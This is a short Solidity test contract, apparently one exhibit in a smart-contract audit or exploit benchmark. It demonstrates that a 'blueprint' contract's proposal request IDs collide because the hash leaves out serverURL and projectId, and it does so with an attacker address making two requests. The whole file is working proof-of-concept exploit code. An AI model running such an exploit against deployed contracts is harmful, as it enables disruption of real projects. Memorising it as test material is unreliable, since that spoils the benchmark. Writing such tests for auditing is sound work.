// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_185_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        address attacker = address(0xBEEF);
        bytes32 projectId1 = keccak256("collision-project-1");
        bytes32 projectId2 = keccak256("collision-project-2");
        string memory base64RecParam = "same-rec-param";
        string memory serverURL1 = "https://backend.example/one";
        string memory serverURL2 = "https://backend.example/two";

        _impact("cond_specific_timing", 1);

        vm.startPrank(attacker);
        bytes32 requestID1 =
            blueprint.createProjectIDAndProposalRequest(projectId1, base64RecParam, serverURL1);
        bytes32 requestID2 =
            blueprint.createProjectIDAndProposalRequest(projectId2, base64RecParam, serverURL2);
        vm.stopPrank();

        // The requestID hash omits serverURL (and projectId), so both requests collide.
        assertEq(requestID1, requestID2, "proposal requestIDs should collide");

        (, bytes32 storedProposal1,) = blueprint.getProjectInfo(projectId1);
        (, bytes32 storedProposal2,) = blueprint.getProjectInfo(projectId2);
        assertEq(storedProposal1, requestID1, "project1 proposal id mismatch");
        assertEq(storedProposal2, requestID2, "project2 proposal id mismatch");

        emit log_named_string(
            "broken_invariant",
            "distinct proposal requests with different serverURL collide on the same requestID"
        );
    }
}
